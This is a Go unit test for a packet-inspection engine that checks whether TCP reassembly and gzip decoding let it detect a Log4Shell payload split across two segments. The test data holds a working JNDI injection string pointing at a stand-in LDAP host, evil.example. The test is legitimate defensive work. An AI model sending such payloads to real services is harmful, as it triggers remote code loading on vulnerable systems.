package cmd

import (
	"bytes"
	"compress/gzip"
	"fmt"
	"testing"

	"github.com/loudmumble/lamprey/pkg/capture"
)

func TestLiveEngineWindowedReassemblyCatchesSplitAndGzippedThreats(t *testing.T) {
	eng, err := newLiveEngine(nil, "", 2.0)
	if err != nil {
		t.Fatal(err)
	}

	// Build a gzipped HTTP response containing a Log4Shell payload, split across two TCP segments
	var gz bytes.Buffer
	zw := gzip.NewWriter(&gz)
	zw.Write([]byte("hello ${jndi:ldap://evil.example/a} world"))
	zw.Close()
	httpResp := fmt.Sprintf("HTTP/1.1 200 OK\r\nContent-Encoding: gzip\r\nContent-Length: %d\r\n\r\n", gz.Len())
	full := append([]byte(httpResp), gz.Bytes()...)
	mid := len(full) / 2

	p1 := &capture.ParsedPacket{
		Timestamp: 100.0,
		IP:        &capture.IPHeader{Version: 4, SrcIP: "10.0.0.2", DstIP: "10.0.0.1", Protocol: capture.ProtoTCP},
		TCP:       &capture.TCPHeader{SrcPort: 80, DstPort: 50000, SeqNum: 1, Flags: capture.TCPAck},
		Payload:   full[:mid],
	}
	p2 := &capture.ParsedPacket{
		Timestamp: 100.1,
		IP:        &capture.IPHeader{Version: 4, SrcIP: "10.0.0.2", DstIP: "10.0.0.1", Protocol: capture.ProtoTCP},
		TCP:       &capture.TCPHeader{SrcPort: 80, DstPort: 50000, SeqNum: uint32(1 + mid), Flags: capture.TCPAck | capture.TCPFin},
		Payload:   full[mid:],
	}

	_, ev1 := eng.process(p1)
	_, ev2 := eng.process(p2) // FIN triggers immediate stream flush & HTTP gzip decode!
	all := append(ev1, ev2...)

	foundIDS := false
	for _, ev := range all {
		if ev.Category == "ids" {
			foundIDS = true
		}
	}
	if !foundIDS {
		t.Fatalf("expected liveEngine windowed reassembly to catch gzipped Log4Shell split across TCP segments, got events: %+v", all)
	}
}
